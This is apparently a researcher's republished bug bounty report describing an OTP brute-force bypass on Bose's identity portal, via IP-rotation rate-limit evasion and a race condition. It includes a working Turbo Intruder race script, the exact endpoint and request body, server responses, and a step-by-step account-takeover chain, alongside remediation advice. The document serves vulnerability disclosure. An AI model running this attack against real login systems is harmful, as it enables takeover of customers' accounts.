# Finding 2 — OTP Brute-Force Protection Bypass via Race Condition & IP-Based Rate Limit Evasion

<div align="center">

![Report ID](https://img.shields.io/badge/Report--ID-FND--2026--002-181717?style=for-the-badge)
![Severity](https://img.shields.io/badge/Severity-High%20CVSS%203.1%207.5-FF4444?style=for-the-badge)
![Target](https://img.shields.io/badge/Target-myboseid.bose.com-1A1A1A?style=for-the-badge&logo=bluetooth&logoColor=white)
![Status](https://img.shields.io/badge/Status-Technical%20Validity%20Acknowledged-00C853?style=for-the-badge)

</div>

---

## Report Metadata

| Field | Value |
|:------|:------|
| **Report ID** | FND-2026-002 |
| **Title** | OTP Brute-Force Protection Bypass via Race Condition & IP-Based Rate Limit Evasion |
| **Target** | `myboseid.bose.com` (Bose Identity Portal — Azure AD B2C) |
| **Programme** | Bose Corporation — Vulnerability Disclosure Programme on **HackerOne** |
| **Researcher** | Gurpreet Singh |
| **Date** | February 23, 2026 |
| **Severity** | **High** — CVSS 3.1 **7.5** |
| **CVSS Vector** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| **CWE** | [CWE-307: Improper Restriction of Excessive Authentication Attempts](https://cwe.mitre.org/data/definitions/307.html) |
| **Status** | Submitted via HackerOne VDP — triage response received: *"we acknowledge the technical validity of your research"* |
| **Classification** | Original submission marked *CONFIDENTIAL — For Bose Security Team Only*; published here by the author as a public portfolio record |
| **Contact** | redteamofficer@gmail.com |

> **No real customer accounts were touched during this testing.** All testing used the researcher's own test account.

**Figure 1** — HackerOne programme response acknowledging the technical validity of the research:

![HackerOne response email: we acknowledge the technical validity of your research — OTP Brute-Force and Race Condition Bypass on myboseid.bose.com leads to Account Takeover](./hackerone-bose-otp-triage.png)

---

## 1. Summary

Testing of the login and account-creation flow on `myboseid.bose.com` revealed that the **email OTP verification system can be fully bypassed to allow unlimited brute-force guessing of the 6-digit verification code** sent to any user's email. An attacker who knows a victim's email address can systematically guess their OTP and take over the account — **without victim interaction, without phishing, and without any special access.**

Three separate flaws stack on top of each other:

| # | Flaw | Core problem |
|:-:|:-----|:-------------|
| **1** | **IP-based rate limit only** | After 5 wrong OTP attempts from one IP, the counter resets completely on IP rotation. The account itself never locks out in any meaningful timeframe — guessing can continue forever by rotating IPs. |
| **2** | **Account-level lockout engages far too late** | An account lockout exists, but only triggers after a large number of attempts spread across many rotated IPs — by which point the attacker has already had hundreds of guesses against a 1,000,000-keyspace. |
| **3** | **Non-atomic attempt counter (race condition)** | 50 concurrent requests fired at the `VerifyCode` endpoint via Turbo Intruder produced **four different response types — including internal server errors** — direct proof the attempt counter is not atomic. Some requests were evaluated with **zero rate limiting applied**. |

Every claim below is backed by concrete, objective evidence: exact byte counts cross-matched between Burp Repeater and the Turbo Intruder results table, verbatim server error codes, and reproducible steps.

---

## 2. Scope & Authorization

### 2.1 Programme authorisation

Testing was performed under the **Bose HackerOne VDP**. Only in-scope assets were tested, all testing used the researcher's own test email account, and the HackerOne attribution header was present in **every single request**:

```
X-HackerOne-Research: GURPREET SINGH
```

This header was confirmed in the Burp Proxy intercept view (Inspector panel: `X-HACKERONE-RESEARCH: GURPREET SINGH`) and present across all 58 request headers. Fully authorised testing — nothing was hidden.

### 2.2 Assets in scope

| Asset | Why tested |
|:------|:-----------|
| `www.bose.com` | Main site, entry point |
| `myboseid.bose.com` | **Main target** — where the OTP login lives |
| `boseprodb2c.onmicrosoft.com` | Azure AD B2C backend behind the login |
| `main.static.aad.prod.b2c.aws.bose.com` | Static assets for the login flow |

All four Bose domains were added as in-scope targets in Burp Suite scope configuration with subdomains included.

---

## 3. The OTP Flow

### 3.1 Flow

1. The user enters their email on the **"Sign In or Join My Bose"** page.
2. **Send Verification Code** — the server emails a 6-digit code, stated as valid for **5 minutes**.
3. The user types the code and clicks **Next**.
4. The browser sends a `POST` to the `VerifyCode` endpoint.
5. The server checks the code and either logs the user in or returns an error.

### 3.2 Endpoint under test

| Field | Value |
|:------|:------|
| **Host** | `myboseid.bose.com` |
| **Full path** | `/boseprodb2c.onmicrosoft.com/B2C_1A_SFCC_SUSI/SelfAsserted/DisplayControlAction/vbeta/emailVerificationControl/VerifyCode` |
| **Method** | `POST` |
| **Content-Type** | `application/x-www-form-urlencoded; charset=UTF-8` |
| **Body** | `&readonlyEmail=<test-account>&verificationCode=XXXXXX` |
| **Auth needed?** | No — just a CSRF token and session cookies from visiting the login page |
| **OTP format** | 6 digits numeric only — `000000`–`999999` — exactly **1,000,000 possibilities** |
| **OTP valid for** | 5 minutes |

Backend confirmed as the live Azure AD B2C stack: `HTTP/2 200`, `X-Build: 1.1.623.0`, `X-Frame-Options: DENY`.

---

## 4. Finding 1 — IP-Based Rate Limit Only, No Real Account Lockout

**SEVERITY: HIGH**

### 4.1 Lockout after 5 attempts (same IP)

Submitting the wrong OTP (`123456`) repeatedly from one IP in Burp Repeater — after exactly **5 wrong attempts** the server returned:

```
HTTP/2 400
Content-Type: text/json; charset=utf-8
Content-Length: 100
X-Frame-Options: DENY
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
X-Xss-Protection: 1; mode=block

{
  "status": "400",
  "errorCode": "UserMessageIfMaxRetryAttempted",
  "message": "You have exceeded the number of retries allowed."
}
```

> **Reference measurement:** the total size of this `MaxRetryAttempted` response was exactly **2,478 bytes** (Burp Repeater status bar: `2,478 bytes | 320 millis`). This number becomes the baseline for the race-condition analysis in Section 5.

### 4.2 IP rotation resets the counter completely

After the lockout, the VPN was switched to a different endpoint (new source IP) and the identical wrong-OTP request was replayed:

```json
{
  "status": "400",
  "errorCode": "UserMessageIfInvalidCode",
  "message": "You have entered the wrong code."
}
```

**No lockout. No memory of the previous 5 attempts. Counter back to zero.** The lockout is **100% IP-based** — the account has no real-time lockout. Rotation of IPs yields unlimited guessing, and residential proxy services provide millions of IPs for a few dollars. This is trivially automatable.

### 4.3 Account-level lockout triggers far too late

Continuing across multiple IP rotations and an extended period, an account-level lockout did eventually activate — but only after **a large number of total attempts across many different IP addresses**. In a real attack that means **hundreds of OTP guesses already consumed** before any account-level protection applies. With fast proxies and automation, thousands of codes are reachable before the account lockout becomes relevant.

**Full picture:** IP lockout is bypassed by rotating IPs; account lockout exists but engages too late to stop a real attack; **there is no effective protection in place.**

### 4.4 Why this is serious — the math

| Factor | Value |
|:-------|:------|
| 6-digit OTP keyspace | **1,000,000** possible codes |
| Attempts per IP before lockout | **5** |
| IPs to cover full keyspace sequentially | **200,000** |
| Residential proxy availability | Millions of IPs for **under $100 USD** |
| OTP validity window | **300 seconds** per code |
| Account lockout timing | Too late — activates after hundreds of attempts |
| CAPTCHA observed | **None** — fully automatable |

---

## 5. Finding 2 — Race Condition on the OTP Verification Endpoint

**SEVERITY: HIGH**

### 5.1 Turbo Intruder setup

The `VerifyCode` request was loaded into Turbo Intruder with `%s` in place of the OTP value:

```python
def queueRequests(target, wordlists):
    # concurrentConnections=50 creates a large race gate
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=50,
                           requestsPerConnection=1,
                           pipeline=False
                           )
    # We test 50 numbers. Adjust 'i' to test more if the race works
    for i in range(50):
        code = '{:06d}'.format(i)
        # The gate 'race_bose' holds all 50 until they are ready
        engine.queue(target.req, code, gate='race_bose')
    # Firing the gate sends all 50 at the exact same millisecond
    engine.openGate('race_bose')

def handleResponse(req, interesting):
    table.add(req)
```

```http
POST /boseprodb2c.onmicrosoft.com/B2C_1A_SFCC_SUSI/SelfAsserted/DisplayControlAction/vbeta/emailVerificationControl/VerifyCode HTTP/2
Host: myboseid.bose.com
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

&readonlyEmail=<test-account>&verificationCode=%s
```

**Last-byte synchronisation:** all 50 requests are held at the final byte of the gate, then released simultaneously — hitting the server within the same TCP window, before the server can process any one of them and increment the counter.

### 5.2 Results — four different response types from 50 identical concurrent requests

If rate limiting were correct and atomic, every response beyond the 5th would be the identical `MaxRetryAttempted` error at the identical size. Instead, **four completely different response lengths** came back:

| Length | Error code | ~Count of 50 | What this means |
|-------:|:-----------|:------------:|:----------------|
| **2,478 bytes** | `UserMessageIfMaxRetryAttempted` | ~8 | Lockout applied — matches the exact size confirmed in Repeater. Counter reached limit for these. |
| **2,518 bytes** | `UserMessageIfMaxRetryAttempted` | ~22 | Lockout applied — slightly larger response variant. Counter caught up for these. |
| **2,500 bytes** | `UserMessageIfInternalError` | ~8 | **CRITICAL** — server crashed its own rate-limit logic. Non-atomic counter proven. |
| **1,013 bytes** | `UserMessageIfInvalidCode` | ~12 | **CRITICAL** — OTP evaluated with **zero rate limiting**. Counter never incremented. Full lockout bypass. |

**Four different response lengths from 50 identical concurrent requests. This is impossible if the counter is atomic. This is exactly what a race condition looks like.**

#### Response Type 1 — 2,478 bytes — `UserMessageIfMaxRetryAttempted`

Matches the Repeater reference value exactly (`2,478 bytes | 320 millis`). These requests hit the server after the counter had already reached its limit — the lockout applied correctly for these. Notably, Row 0 was among the *first* responses back, while other requests in the same simultaneous batch received completely different responses — proving counter state was already inconsistent from the very beginning of the race window.

#### Response Type 2 — 2,518 bytes — `UserMessageIfMaxRetryAttempted` (variant)

```json
{
  "status": "400",
  "errorCode": "UserMessageIfMaxRetryAttempted",
  "message": "You have exceeded the number of retries allowed."
}
```

Also lockout responses, but 40 bytes larger than the Repeater baseline — a different response path or differing headers/cookies. The counter caught up for these, eventually.

#### Response Type 3 — 2,500 bytes — `UserMessageIfInternalError` (CRITICAL)

```json
{
  "status": "400",
  "errorCode": "UserMessageIfInternalError",
  "message": "The service has encountered an internal error, please try again later."
}
```

**The most important response type in the report.** An internal server error means the server's own code threw an exception it could not handle. During a counter-increment operation, this only happens when **two concurrent requests read and write the same counter variable simultaneously**, leaving the counter in an undefined state — a textbook race condition. A correctly implemented atomic counter (Redis `INCR`, SQL transactions with proper locking) **cannot** produce an internal error from simultaneous reads and writes. Approximately **8–10 of the 50 concurrent requests crashed the server's own rate-limit logic** — direct, undeniable proof the counter is non-atomic.

#### Response Type 4 — 1,013 bytes — `UserMessageIfInvalidCode` (CRITICAL)

```json
{
  "status": "400",
  "errorCode": "UserMessageIfInvalidCode",
  "message": "You have entered the wrong code."
}
```

The normal wrong-code response — **no mention of rate limiting, no mention of retries**. The counter had not incremented for these requests at all; they **completely bypassed the lockout**. In a real attack, if the correct OTP had been in this group, the attacker would not receive a wrong-code error — they would receive a **successful login**. The rate limit would have done absolutely nothing.

**Batch stats:** `Reqs: 50 · Completed: 50 · Duration: 4s · RPS: 13 · Connections: 100 · Retries: 0 · Fails: 0`.

---

## 6. Attack Chain — How It Fits Together

1. Obtain the victim's email address (breach dumps, LinkedIn — emails are not secret).
2. Enter the victim's email at `myboseid.bose.com`, click **Send Verification Code** — a 6-digit OTP is emailed, valid for 5 minutes.
3. Fire 50 concurrent requests (`000000`–`000049`) via the Turbo Intruder race gate. **~12 requests are evaluated with no rate limiting at all.** If the correct code is in that group — **game over, logged in**.
4. If not, note the ~8 internal errors confirming the race is active, rotate IP, continue from `000050`.
5. Every sequential IP lockout (5 attempts) is defeated by rotation; every race batch yields ~12 unlimited evaluations; the account-level lockout does not trigger in time.
6. Continue through the keyspace — automated path through all 1,000,000 codes for the cost of a cheap proxy subscription. The victim has no idea.
7. On the correct code the server returns a valid session — **fully authenticated as the victim**.

### The numbers

| Value | Result |
|:------|:-------|
| Total OTP possibilities | 1,000,000 |
| Attempts before IP lockout | 5 |
| IPs needed — full keyspace (sequential) | 200,000 |
| IPs needed with race batches (~4× improvement) | ~50,000 |
| Cost of proxy infrastructure | Under $100 USD |
| OTP validity window | 5 minutes per code |
| Victim interaction needed | **Zero** |
| Special access needed | **Zero** |
| Account lockout timing | Too late to matter |

---

## 7. Impact

If exploited successfully:

- **Full access** to the victim's Bose account — name, email, phone number, shipping addresses.
- Full **order history** and owned-product visibility.
- Saved **payment method details** — card type, last 4 digits, billing address.
- Ability to **change shipping address and redirect orders**.
- Ability to **deregister or factory-reset** the victim's Bose devices.
- Ability to **lock the victim out** of their own account.
- **No anomaly in login logs** — the attacker authenticates with the legitimate, correct OTP, leaving nothing suspicious on Bose's side.

Every customer using this login portal is potentially at risk. The attack is **fully automatable, requires zero victim interaction, and leaves no obvious trace**.

---

## 8. Remediation

### 8.1 Tie the rate limit to the account, not the IP

- Store the attempt counter in a database or Redis **keyed on the email address (or CSRF session token)** — never the source IP.
- After **5 failed attempts for a given email, invalidate that OTP entirely** and force a new code request — don't just block the IP, kill the active code.
- Add **exponential backoff at the account level**: 1 minute → 5 minutes → 15 minutes…
- Alert when any single email address receives **more than 3 OTP send requests within 10 minutes**.

### 8.2 Make the counter atomic

- **Redis `INCR`** — increment first, then check the result against the limit; reject before evaluating the OTP. One operation, not three.
- Or SQL with **`SELECT FOR UPDATE` / row-level locking** so two concurrent requests can never both read the same counter value.
- Add **request deduplication per session** — simultaneous requests for the same session token are treated as one.

### 8.3 Additional hardening

- **Longer OTPs** — 6 numeric digits (10⁶) is too small; 8 alphanumeric characters ≈ 2.8 trillion possibilities makes brute force impractical even if rate limiting fails.
- **Shorter validity** — 2 minutes instead of 5 halves the attack window.
- **CAPTCHA after 2 wrong attempts** — breaks fully automated attacks immediately.
- **Bind OTP to device/session** — flag or reject submissions from a different IP than the one that requested the code.

---

## 9. Reproduction

### 9.1 IP bypass (Finding 1)

1. Go to `myboseid.bose.com`, enter a valid email, click **Send Verification Code**.
2. Load the `POST VerifyCode` request in Burp Repeater.
3. Submit a wrong OTP (e.g. `123456`) **five times from the same IP** → 5th response: `UserMessageIfMaxRetryAttempted`.
4. Change IP (switch VPN endpoint).
5. Send the same wrong OTP → `UserMessageIfInvalidCode` — **counter reset**, 5 more attempts.
6. Repeat indefinitely.

### 9.2 Race condition (Finding 2)

1. Request a verification code for a test email.
2. Send the `VerifyCode` POST to **Turbo Intruder**; replace `verificationCode` with `%s`.
3. Use the script from Section 5.1 (`concurrentConnections=50`, `gate='race_bose'`, `range(50)`).
4. Click **Attack** and observe four response lengths: **2,478 / 2,518 / 2,500 / 1,013 bytes**.
5. `2,500` → `UserMessageIfInternalError` (rate-limit logic crashed).
6. `1,013` → `UserMessageIfInvalidCode` (requests evaluated with zero rate limiting).

---

## 10. Evidence

- **Figure 1** (top of report) — HackerOne programme response: *"we acknowledge the technical validity of your research"* — [view full image](./hackerone-bose-otp-triage.png)

The original submission additionally included Burp Suite screenshots for every claim: scope configuration with all four in-scope domains, the `X-HackerOne-Research` attribution header in the intercept view, the Repeater lockout response with the `2,478 bytes` reference measurement, and the full Turbo Intruder results table showing all four response types across the 50-request batch.

---

## 11. Researcher Statement

Testing was performed **exclusively against the researcher's own test account**. No real Bose customer accounts were touched, no data was collected, and no account takeover was actually performed. Testing stopped as soon as the evidence was sufficient to document the vulnerability.

Every claim is backed by concrete, objective evidence — the four distinct response lengths from the Turbo Intruder batch, the 2,478-byte reference value cross-matched from Repeater, the internal server errors from counter corruption, and the zero-rate-limited wrong-code responses together form a complete picture of the backend behaviour.

---

## 12. Disclosure Timeline

| Date | Event |
|:-----|:------|
| **February 23, 2026** | Full vulnerability report submitted via the **Bose Corporation VDP on HackerOne** — CVSS 7.5, CWE-307, complete reproduction steps and evidence |
| **Subsequently** | HackerOne programme response received: *"Thank you for your detailed report on the OTP vulnerabilities at `myboseid.bose.com`… we acknowledge the technical validity of your research."* |

---

## 13. Tools

![Burp Suite Community](https://img.shields.io/badge/Burp_Suite_Community-FF6633?style=flat-square&logo=burpsuite&logoColor=white)
![Turbo Intruder](https://img.shields.io/badge/Turbo_Intruder-FF6633?style=flat-square&logo=burpsuite&logoColor=white)
![Firefox](https://img.shields.io/badge/Firefox-FF7139?style=flat-square&logo=firefoxbrowser&logoColor=white)
![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=flat-square&logo=kalilinux&logoColor=white)
![HackerOne](https://img.shields.io/badge/HackerOne-494649?style=flat-square&logo=hackerone&logoColor=white)

---

## 14. References

- [MITRE CWE-307 — Improper Restriction of Excessive Authentication Attempts](https://cwe.mitre.org/data/definitions/307.html)
- [OWASP Authentication Cheat Sheet — Rate Limiting](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Automated Threats to Web Applications — OTP Guessing](https://owasp.org/www-community/attacks/OWASP_Automated_Threats_to_Web_Applications)

---

<div align="center">

**Gurpreet Singh** — IT Operations Analyst (Systems & Security) · Offensive Security Researcher

*Original submission marked CONFIDENTIAL — For Bose Security Team Only. Republished by the author as a portfolio record.*

#BugBounty #HackerOne #RaceCondition #OTPBruteForce #AccountTakeover #AzureADB2C #RateLimitBypass #WebAppSec #CyberSecurity #CWE307

</div>
